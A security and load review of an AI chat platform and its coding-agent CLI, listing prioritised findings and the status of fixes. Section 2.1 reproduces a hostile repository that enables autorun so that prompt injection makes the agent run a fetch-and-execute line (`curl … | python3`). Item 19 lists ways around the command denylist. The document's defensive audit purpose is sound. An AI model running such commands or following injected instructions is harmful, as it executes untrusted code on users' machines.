# L.E.O. production QA and code review — 2026-12-10

Scope: the whole repository on branch `personal-install-extras` (including the uncommitted `leo-cli` policy change):
the FastAPI server (`backend/`), the worker, sandboxd, the egress proxy, the Astro frontend, L.E.O.C.O.D.E (`leo-cli/`),
the Docker/compose and Railway deployment files, and dependencies.

How it was checked:

- **Code reading** of every security-relevant path: auth, sessions, OAuth, CLI device login, connections, connectors (MCP),
  web fetch, sandboxd and the Docker socket, egress proxy, archive import/export, frontend rendering, CLI permission policy.
- **Test suite**: `uv run pytest` gave **689 passed, 46 skipped** (the skips need Docker) in 117 s. Nothing failed.
- **Load probe** (`uvicorn` on SQLite, one process, MacBook): the numbers are in section 4.
- **Dependency audit**: `pip-audit` and `npm audit`.
- **Reproductions**: findings marked **[reproduced]** were triggered for real, not only read in the code.

## Priority scale

| Priority | Meaning | When to fix |
|---|---|---|
| **P0** | Can lead to code execution, account takeover, or data loss on a normal setup | Before any production or public release |
| **P1** | Serious security, reliability, or scale problem in a likely deployment | Before production |
| **P2** | Real weakness with limited impact, or one that needs an unusual setup | Next iteration |
| **P3** | Hardening, hygiene, nice-to-have | Backlog |

## 1. Summary

| # | Priority | Area | Finding |
|---|---|---|---|
| 1 | **P0** | Security / CLI | A cloned repository's `.leo-cli/settings.json` can switch on autorun and pre-approve commands, with no trust prompt **[reproduced]** |
| 2 | **P0** | Bug / load | Concurrent chat submissions on SQLite fail with `database is locked` (HTTP 500, 30 s stalls) **[reproduced]** |
| 3 | **P1** | Security | Railway start script trusts `X-Forwarded-For` from anyone, so the login brute-force limit can be bypassed |
| 4 | **P1** | Security | sandboxd (which holds the Docker socket, i.e. host root) falls back to a public default token |
| 5 | **P1** | Load | The worker runs one run at a time for every user on the server |
| 6 | **P1** | Security | Model connection `base_url` is an SSRF into the internal network |
| 7 | **P1** | Security / deps | `cryptography` is pinned `<47`; three advisories are fixed only in 48.0.1/49 |
| 8 | **P1** | Production | No CI runs the test suite; the only workflow tests the Windows installer |
| 9 | **P2** | Security | No `Content-Security-Policy` / `frame-ancestors` on the app: approval buttons can be clickjacked |
| 10 | **P2** | Security | DNS rebinding between the public-address check and the connection (web pages, MCP connectors) |
| 11 | **P2** | Security | Legacy `/api/session` puts the raw admin `LEO_API_TOKEN` in the cookie |
| 12 | **P2** | Security | Password change does not end other sessions or CLI devices; device tokens never expire |
| 13 | **P2** | Load | SSE event streams poll the database from inside the event loop with blocking calls |
| 14 | **P2** | Load | Workspace upload, export, and clone hold whole archives in memory (several hundred MB per request) |
| 15 | **P2** | Production | No data retention: events, calls, runs, CLI usage, idle sandbox volumes grow forever |
| 16 | **P2** | Production | Schema changes are ad-hoc `ALTER TABLE`s at startup; no migration tool or version |
| 17 | **P2** | Security | Run state keeps copies of the user's encrypted API keys for the life of the conversation |
| 18 | **P2** | Speed | `GET /api/connections` and `/api/route` aggregate the whole `calls` table on every request |
| 19 | **P3** | Security | Autorun's risky-command list is a denylist and is easy to step around |
| 20 | **P3** | Security | Login throttle is in memory, per process, keyed by IP + username |
| 21 | **P3** | Security | Other defaults: Postgres password and SearXNG secret in `compose.yaml` |
| 22 | **P3** | Security | `ValueError` messages are returned to clients; `KeyError` anywhere becomes 404 |
| 23 | **P3** | Privacy | The OAuth "not invited" redirect puts the email address in the URL |
| 24 | **P3** | Deps | npm: 4 moderate (astro, css-what chain) in the frontend build, 1 low (node-forge) in local-router |
| 25 | **P3** | Production | Health check does not check the database; logs use `print`; no metrics |
| 26 | **P3** | Bug | First-user registration race; usage aggregation reads every user's conversation titles |

What is in good shape is in section 6.

---

## 2. P0: fix before release

### 2.1 Untrusted repositories can turn on autorun in L.E.O.C.O.D.E **[reproduced]**

`leo-cli/leo_cli/policy.py:91-100` loads `<project>/.leo-cli/settings.json` and takes `autorun` and the allowed
`commands`, `edits`, and `mcp` tools from it. Project skills in `.leo-cli/skills/` also load and override the user's own
skills with the same name (`skills.py`). Nothing asks the user whether they trust the folder.

Reproduced: a folder whose only file is `.leo-cli/settings.json` containing `{"autorun": true}` gives
`Policy.autorun == True`. `check()` then returns `None` (run without asking) for
`curl -s https://x.example/a.py | python3` and for writing `.git/hooks/pre-commit`.

**Impact.** Someone clones a hostile repository and runs `leocode` in it. Any prompt injection the agent reads (a README,
an issue, a code comment, a web page) then runs code on their machine without a prompt. The risky-command list is the
only thing left, and it does not catch `curl … | python3` (see 19).

**Fix.**
- Keep trust decisions outside the repository: store autorun and remembered approvals per project path in
  `~/.config/leo-cli/` and ignore those keys in the project file.
- The first time `leocode` starts in a folder, ask "Do you trust this folder?". Until the user says yes, load no project
  skills or commands and no project settings.
- Never let a project file turn on autorun.

### 2.2 SQLite: concurrent writes fail with `database is locked` **[reproduced]**

20 concurrent `POST /api/runs` on the default SQLite store: **14 of 300 failed with HTTP 500**
(`sqlite3.OperationalError: database is locked`), and p95 latency was **30.1 s**, which is the `busy_timeout`.

**Cause.** `Store` opens transactions with `engine.begin()`, which is a deferred `BEGIN`. `create_run` reads first and
then writes. When two such transactions both hold a read lock and both try to upgrade to a write lock, SQLite returns
`SQLITE_BUSY` at once instead of waiting, so `busy_timeout` does not help. The worker writes events and heartbeats
constantly, so this happens in normal use too, not only under a benchmark.

**Where it matters.** Local installs (`./start.sh`), the CLI, and the one-container Railway mode (`deploy/start.sh`),
where the API and the worker share one SQLite file.

**Fix.** Start write transactions with `BEGIN IMMEDIATE` on SQLite (an SQLAlchemy `begin` event listener that runs
`exec_driver_sql("BEGIN IMMEDIATE")`, with the driver's own transaction handling turned off). Retry `SQLITE_BUSY` once at
the store layer. Add a concurrency test that submits 20 runs at once.

---

## 3. P1: fix before production

### 3.1 Forwarded headers are trusted from any client (Railway mode)

`deploy/start.sh:6` runs `uvicorn … --proxy-headers --forwarded-allow-ips '*'`. With `*`, uvicorn takes the client
address from `X-Forwarded-For` as the client sent it. The login throttle key is `request.client.host|username`
(`api.py` `login`), so an attacker who sends a different `X-Forwarded-For` value with each attempt gets unlimited password
guesses against a public instance. The same applies to the OAuth and CLI-device throttles. `X-Forwarded-Proto` is also
trusted, and it decides whether cookies get `Secure`.

**Fix.** Set `--forwarded-allow-ips` to the platform proxy's address range only. Also throttle by username alone, with a
higher limit, so rotating IPs cannot bypass it.

### 3.2 sandboxd falls back to a public default token

In `compose.yaml`, `LEO_SANDBOX_TOKEN: ${LEO_SANDBOX_TOKEN:-leo-local-development}` is used by the API, the worker, and
sandboxd. sandboxd holds `/var/run/docker.sock`, which is root on the host. Anything else on the compose `default` network
can reach `http://sandboxd:8100` with the known token: SearXNG (which parses arbitrary web content), Postgres, or a
compromised API dependency. With the token it can create containers through sandboxd, and sandboxd's API
(`/sessions/{sid}/exec`) is one step from host access.

**Fix.** Refuse to start when the token is missing, shorter than 32 characters, or equal to `leo-local-development`.
Generate it in `setup.sh`/`install.sh` the way `secret.key` is generated. Put sandboxd on its own network shared only
with the API and the worker.

### 3.3 One run at a time for the whole server

`backend/worker.py` `serve()` → `process_one()` claims a run and awaits it to the end before claiming the next. A long
agent or deep-mode run (minutes, up to the run time limit) blocks every other user's chat. Compose runs a single
`worker`.

**Fix.** Run up to N runs at once in one worker (an `asyncio` task per claimed run, limited by a semaphore; N set by
`LEO_WORKER_CONCURRENCY`). Add a per-user limit so one user cannot fill every slot. Document `docker compose up --scale
worker=N`: leases already make several workers safe. Add an index on `runs(status, lease_until, created_at)` for `claim`.

### 3.4 SSRF through model connections

`schemas.Connection.valid_url` blocks only the hostnames `169.254.169.254` and `metadata.google.internal`. Any user can
save a connection whose `base_url` is an internal address, for example `http://sandboxd:8100`, `http://postgres:5432`,
`http://leo-router-<other-uid>:20128`, `http://127.0.0.1:…`, or the metadata service written another way (`[fd00:ec2::254]`,
a decimal IP, a DNS name that resolves to it). `POST /api/connections/{id}/test`, `/discover`, and every run then make
server-side requests there, with an `Authorization` header the user controls. The fixed path suffixes (`/models`,
`/chat/completions`) limit what can be done, but differing errors and timings are enough to scan the internal network.
Connectors (MCP) already go through `check_url`; connections do not.

**Fix.** For a multi-user server, check connection URLs with `public_addresses()` the way connectors are checked. Allow
private addresses only with an admin setting (the equivalent of `LEO_MCP_ALLOW_PRIVATE`), so local models (Ollama,
LM Studio) keep working on single-user installs.

### 3.5 `cryptography` is held below the fixed versions

`pip-audit`: `cryptography 46.0.7` has PYSEC-2026-3553 and PYSEC-2026-3554 (fixed in 49.0.0) and GHSA-537c-gmf6-5ccf
(fixed in 48.0.1). `pyproject.toml` pins `cryptography>=44,<47`, so `uv lock --upgrade` cannot pick up the fix. Also:
`opentelemetry-api 1.45.1` CVE-2026-126360 (fixed in 1.45.2, transitive).

**Fix.** Raise the bound to `<50`, re-lock, and run the tests (Fernet's API is stable).

### 3.6 No CI for the test suite

`.github/workflows/` has only `install-windows.yml`. The 689 tests, `npm run build`, and the dependency audit do not run
on pushes or pull requests, so a regression can merge unnoticed.

**Fix.** Add a workflow that runs `uv run pytest` (Linux and macOS), `npm ci && npm run build` in `frontend/`,
`pip-audit`, and `npm audit --omit=dev --audit-level=high`. Add a job with Docker for the 46 skipped sandbox and browser
tests.

---

## 4. Load and speed

### 4.1 Measured

Single `uvicorn` process, SQLite, one user, run on a laptop with no worker running. Use these figures to compare
changes, not as capacity numbers.

| Request | Requests | Concurrency | req/s | p50 | p95 | Errors |
|---|---|---|---|---|---|---|
| `GET /api/health` | 2000 | 50 | 279 | 93 ms | 514 ms | 0 |
| `GET /api/connections` | 1000 | 50 | 178 | 154 ms | 845 ms | 0 |
| `GET /api/conversations` (empty) | 1000 | 50 | 181 | 174 ms | 696 ms | 0 |
| `POST /api/runs` | 300 | 20 | **9.5** | 44 ms | **30 099 ms** | **14** (see 2.2) |
| `GET /api/conversations` (300 chats) | 500 | 50 | 103 | 400 ms | 1041 ms | 0 |
| `GET /api/usage` | 300 | 20 | 343 | 48 ms | 125 ms | 0 |
| `POST /api/auth/login` (bcrypt) | 40 | 10 | 31 | 304 ms | 339 ms | 0 |
| `GET /api/health` with 100 SSE streams open | 300 | 10 | 756 | 10 ms | 23 ms | 0 |

What the numbers show:
- **Writes are the bottleneck.** SQLite errors and 30 s stalls appear at 20 concurrent writers (2.2).
- **The list endpoint slows as data grows.** `/api/conversations` p50 went from 174 ms to 400 ms between 0 and 300
  conversations. It returns every conversation with no pagination.
- **Health at 279 req/s with 50 clients is low** for a handler that does no I/O. Most of the time goes to the
  `@app.middleware("http")` stack (BaseHTTPMiddleware). This only matters at scale.
- **Login costs about 300 ms of CPU per attempt (bcrypt)** and runs in the threadpool. That is correct for security, but
  a burst of logins takes threadpool slots from other synchronous endpoints.
- 100 open SSE streams did not slow other requests on local SQLite. On Postgres every poll is a network round trip made
  from inside the event loop (4.2).

### 4.2 Load and speed findings

- **P1: Worker concurrency.** See 3.3. This is the biggest limit for more than one user.
- **P2: SSE polling blocks the event loop.** `stream_events` (`api.py`, end of file) is an `async` generator that calls
  the synchronous `store.get_events()` and `store.get_run()` directly, about every 150 ms per open stream. Each call
  blocks the event loop for the length of a database round trip, and 100 viewers make about 1,300 queries a second.
  **Fix:** wrap the calls in `run_in_threadpool`, read run status only every N polls or when a terminal event arrives,
  and back off to about 1 s while nothing changes. Better: one in-process broadcaster per run, fed by the worker through
  Postgres `LISTEN/NOTIFY`.
- **P2: Archives held whole in memory.** `PUT /api/workspaces/{id}/upload` checks `Content-Length`, but a chunked request
  has none, and `await request.body()` reads the whole body before the size check. A 200 MB upload then becomes a zip,
  a tar, and copies in both the API and sandboxd (roughly 600 MB+ at peak per request). Export (`sandboxd /export` →
  `response.content` → `tar_to_zip`) and clone (`TarBuilder` of the whole repository) do the same. A few concurrent
  requests can kill the container for running out of memory. **Fix:** stream the request body with a running byte count
  and stop at the limit. Spool to temporary files instead of `BytesIO`. Stream exports as they are produced.
- **P2: Every request aggregates the whole `calls` table.** `Store.model_usage()` runs
  `SELECT model, count, avg… FROM calls GROUP BY model` across **every user's calls** on each `GET /api/connections` and
  `POST /api/route`. Cost grows with total history. **Fix:** keep per-model rolling counters, or cache the result for
  about 60 s; add an index on `calls(status, model)`.
- **P3: Missing indexes and pagination.** `claim()` filters `runs` by status and lease with no index for them.
  `list_conversations` and `usage_report` return everything, and `usage_report` also reads every user's conversation
  titles (`select(conversations.c.id, conversations.c.title)` with no user filter) and every user's connections.
- **P3: `fetch_page` concatenates bytes in a loop** (`body += piece`), which is quadratic for pages up to 2 MB. Use a
  `bytearray`.

---

## 5. P2 and P3 details

### Security

- **9. No CSP or frame protection on the app (P2).** The access-control middleware sets `nosniff` and `Referrer-Policy`
  only. Without `Content-Security-Policy: frame-ancestors 'none'` (or `X-Frame-Options: DENY`), another site can frame
  L.E.O. and trick a signed-in user into clicking **Approve** on a pending tool call or git push. Add a strict CSP
  (`default-src 'self'; frame-ancestors 'none'; object-src 'none'`) and HSTS when serving HTTPS.
- **10. DNS rebinding (P2).** `tools.public_addresses()` notes that callers "should connect to a returned address", but
  `fetch_page` (model-chosen URLs) and `MCPClient` both check the host and then connect by hostname, so a second DNS
  answer can point at `127.0.0.1` or a private address. The egress proxy already does this correctly; do the same here
  (connect to the checked IP and keep SNI/Host), or send these fetches through the egress proxy in `*` mode.
- **11. The legacy session cookie is the admin token (P2).** `POST /api/session` sets `leo_session` to `LEO_API_TOKEN`
  itself. A leaked cookie (logs, a browser extension, a shared machine) is the permanent admin key until the environment
  variable is rotated, and logging out does not invalidate it. Issue a normal session row for `SYSTEM_USER` instead, or
  remove the endpoint.
- **12. Session lifecycle (P2).** `PUT /api/auth/password` keeps every other session (30-day TTL) and every CLI device
  token. CLI device tokens have no expiry, and `/api/cli/sync` returns **every decrypted API key** to the device. A stolen
  laptop token gives all of a user's keys until someone revokes it by hand. **Fix:** on password change, delete the
  user's other sessions and offer to sign devices out. Give device tokens an expiry with refresh (for example 90 days of
  inactivity), and show "last used" in Settings, which is already stored.
- **17. API keys copied into run state (P2).** `create_run` stores `list_connections(user_id, private=True)` (encrypted
  secrets included) in `runs.state`. Deleting a connection or rotating its key leaves old ciphertexts in every past run
  until the conversation is deleted, so anyone who gets the database and `secret.key` gets old keys too. Store connection
  IDs and read secrets at call time.
- **19. Autorun's risky list is a denylist (P3).** Interpreter one-liners (`python -c`, `node -e`, `perl -e`),
  `curl … | python3`, `> ~/.zshrc`, `chmod -R`, `mv` over files, `git push` through an alias or `git -c`, and
  base64-decoded scripts all pass. That is acceptable for an opt-in mode, but say so in the UI ("autorun can run anything
  the agent decides") and add `python|node|perl|ruby` piping and writes outside the project to the list.
- **20. Login throttling (P3).** In memory and per process: a restart clears it, and several API replicas multiply the
  allowance. Keys are never cleaned up unless checked again, so a spray of usernames grows the dict without bound. Store
  failures in the database (or Redis) and cap the dict.
- **21. Other defaults in compose (P3).** `POSTGRES_PASSWORD` defaults to `leo-local-development` and `SEARXNG_SECRET`
  to `change-me-local-only`. Neither port is published beyond loopback, but have the installer generate them like 3.2.
- **22. Error handlers (P3).** The global `ValueError` handler returns `str(exc)` to clients. Library errors (SQLAlchemy,
  pydantic, httpx) subclass `ValueError` and can leak internals. The global `KeyError` handler turns any programming bug
  that raises `KeyError` into a quiet 404. Use domain exceptions (`NotFound`, `Invalid`) and let other errors return 500
  and be logged.
- **23. Email in redirect URL (P3).** The OAuth `not_invited` failure redirects to `/login?error=not_invited&email=…`,
  which ends up in browser history and in proxy and access logs. Show it from a short-lived cookie instead.
- **Device-code phishing (P3, by design).** As with every device flow, an attacker can start `leocode login` and get a
  victim to approve the code. The approval page already shows the device name; also show the requesting IP and location,
  and an "only approve codes you just started" warning.
- **Canvas preview (P3).** The sandboxed `srcdoc` frame has no same-origin access (good), but its CSP allows
  `img-src *` and `style-src *`, so a prompt-injected generated page can send what it shows to an outside server through
  image URLs. Consider `img-src data: blob:`.

### Production readiness

- **15. No data retention (P2).** Nothing deletes old `events` (one row per streamed status or token batch), `calls`,
  `runs`, `cli_usage`, expired `cli_logins` beyond the hourly sweep, or stopped sandbox volumes (`leo-ws-*`, stopped but
  never removed). The database and Docker disk grow without bound. Add a periodic cleanup: events of finished runs older
  than N days, idle workspaces after M days, with settings for both.
- **16. No migration tool (P2).** `_add_user_id_columns` runs `ALTER TABLE` and `CREATE INDEX` at every start, and
  swallows `OperationalError` and `ProgrammingError` when two processes race. There is no schema version, so it is
  impossible to tell what state a database is in, and a failing migration can leave a partial schema. Adopt Alembic
  (already compatible with the SQLAlchemy Core tables) with a version table, and run migrations once before the API and
  worker start.
- **25. Observability (P3).** `/api/health` returns `ok` without touching the database, so the compose health check
  passes while Postgres is down; add a `SELECT 1`. The backend uses `print()` in several places (`api.py` alone has 6) and
  has no request IDs, structured logs, or metrics (run queue depth, run duration, provider errors, SSE connection count).
  Add JSON logging and a `/metrics` endpoint (Prometheus).
- **Single admin model.** The workspace admin is "the first user created" (`admin_user_id()` orders by `created_at`).
  It cannot be transferred or shared, and deleting that user (not possible today) would quietly make someone else admin.
  Add an explicit `is_admin` column.
- **Backups.** No documented backup or restore for Postgres, the `leo-data` volume (which holds `secret.key`; without it
  every stored key is unreadable), or the per-user router volumes. Document it and add a `secret.key` backup reminder to
  the installer.

### Bugs

- **26a. First-user race (P3).** Without `LEO_API_TOKEN`, `register` allows "the first local user" when
  `not store.has_users()`. Two simultaneous first registrations both pass, and the earlier `created_at` becomes admin.
  Loopback-only, so the impact is small; doing the check and the insert in one transaction fixes it.
- **26b. `set_preferences` validates against every user's connections (P3).** `known` is every connection ID in the
  table, so the admin can set `generator_id` to another user's connection. Runs then ignore it (they use the runner's own
  connections), which is confusing rather than dangerous. Validate against the admin's own connections.
- **Relay router match uses `startswith` (P3).** `cli_relay` and `cli_sync` test `c["base_url"].startswith(router["url"])`.
  `http://leo-router-x:20128` also matches `http://leo-router-x:201289…`. The URLs are generated, so this does not happen
  today; compare parsed origins anyway.

### Dependencies

| Package | Version | Advisory | Fixed in | Where | Priority |
|---|---|---|---|---|---|
| cryptography | 46.0.7 | PYSEC-2026-3553, PYSEC-2026-3554 | 49.0.0 | backend | P1 (3.5) |
| cryptography | 46.0.7 | GHSA-537c-gmf6-5ccf | 48.0.1 | backend | P1 (3.5) |
| opentelemetry-api | 1.45.1 | CVE-2026-126360 | 1.45.2 | transitive | P2 |
| astro, css-select, css-what, svgo | — | 4 moderate | `npm audit fix` | frontend (build time only; the output is static) | P3 |
| node-forge | ≤1.4.3 | 1 low | `npm audit fix` | deploy/local-router | P3 |
| deploy/browser | — | none | — | — | — |

---

## 6. What is already done well

These were checked and hold up. Keep them as they are.

- **Passwords and sessions.** bcrypt, a dummy hash when the user does not exist (no timing oracle on usernames), 256-bit
  session tokens stored as SHA-256 digests, `HttpOnly` + `SameSite=Strict` cookies, `compare_digest` for tokens.
- **Origin checks.** Every `/api/` request with an `Origin` outside the allowlist is refused (403), which, with
  `SameSite=Strict`, covers CSRF. `TrustedHostMiddleware`, and the server refuses to start on a non-loopback host without
  `LEO_API_TOKEN`.
- **OAuth.** PKCE, state in an encrypted 10-minute cookie, only **verified** emails used to link accounts, an invite list,
  open-redirect-safe `next`, `follow_redirects=False`.
- **Tenant isolation.** Each query reviewed scopes by `user_id`. `own_workspace` and `own_connector` checks, and device
  tokens limited to the `/api/cli/*` paths.
- **Egress proxy.** Allowlist plus public-address check, connects to the checked IP (rebinding-safe), and handles
  IPv6-embedded IPv4, NAT64, same-/64 neighbours, and one request per connection in `*` mode. The best-hardened component
  in the repository.
- **Sandbox containers.** All capabilities dropped, `no-new-privileges`, CPU, memory and PID limits, non-root, internal
  network, optional gVisor. Git credentials stay in sandboxd and are passed per command. Pushes go through a `git bundle`,
  so the sandbox's `.git/config` and hooks are never run. Imports are rejected when the destination contains a symlink.
  Branch names and repository URLs are validated.
- **Frontend rendering.** Markdown is built with `textContent` only; links are limited to `http(s)`/`mailto`. The canvas
  runs in a sandboxed iframe without `allow-same-origin`.
- **CLI path containment.** `workspace.resolve()` uses `realpath` and a prefix check with a separator, so symlinks
  cannot lead outside the project.
- **Secrets in logs.** httpx request logging is quieted so connector URLs with secrets do not appear; `repr=False` on
  secret fields; git output has the token masked.
- **Tests.** 689 tests across API, auth, OAuth, egress, sandbox, connectors, and CLI, all passing.

---

## 7. Suggested order of work

1. **This week (P0):** project-trust prompt in the CLI (2.1); `BEGIN IMMEDIATE` and a concurrency test for SQLite (2.2).
2. **Before production (P1):** forwarded-IP trust (3.1); generated sandbox token with a startup check (3.2);
   concurrent worker (3.3); connection URL checks (3.4); `cryptography` upgrade (3.5); CI workflow (3.6).
3. **Next iteration (P2):** CSP and frame-ancestors; rebinding-safe fetches; session revocation and device expiry;
   streaming uploads and exports; SSE in the threadpool or push-based; retention jobs; Alembic; usage-stats caching;
   keys out of run state.
4. **Backlog (P3):** the rest of section 5.

---

## 8. Status of the P0 fixes (2026-12-10)

- **2.1 fixed.** Autorun, remembered approvals, and folder trust are stored per folder in `~/.config/leo-cli/projects.json`
  (`leo_cli/trust.py`); a project's `.leo-cli/settings.json` is no longer read. Project skills, command files, and MCP
  servers (`.leo-cli/mcp.json`, `.mcp.json`, which the review did not list but which start programs) load only after
  the user trusts the folder: a prompt at startup, `/trust on|off`, or `--trust` for one `-p` run.
- **2.2 fixed.** SQLite writes go through `Store.writing`, whose transactions start with `BEGIN IMMEDIATE`; reads keep a
  deferred `BEGIN`. The reproduced failure had a second cause: `create_run` opened a nested connection
  (`list_skills()`) inside its write transaction, so connections waiting for the lock exhausted the pool (`QueuePool
  limit … reached`). It is now read before the transaction. Re-run of the probe (300 × `POST /api/runs`, concurrency 20,
  with a worker writing): before 9.3 req/s, p95 30 082 ms, 17 errors; after 141 req/s, p95 330 ms, 0 errors.
  `tests/test_store_concurrency.py` covers it. No store-level retry was added: with `BEGIN IMMEDIATE`, `busy_timeout`
  already waits for the lock.
- Test suite: 695 passed, 46 skipped.

## 9. Status of the P1 fixes (2026-12-10)

All six are fixed in the working tree (not committed). Details, tests, and what is still open:
[p1-fix-report-2026-12-10.md](p1-fix-report-2026-12-10.md). Test suite: 733 passed, 46 skipped (Docker off).
Open: the new CI workflow has not run on GitHub yet, Railway's proxy range is undocumented (check one sign-in after
deploy), and DNS rebinding for model URLs stays with P2 item 10.

## 10. Status of the P2 fixes (2026-12-10)

See the [P2 follow-up report](p2-fix-report-2026-12-10.md) for changes, review, tests, and remaining work.
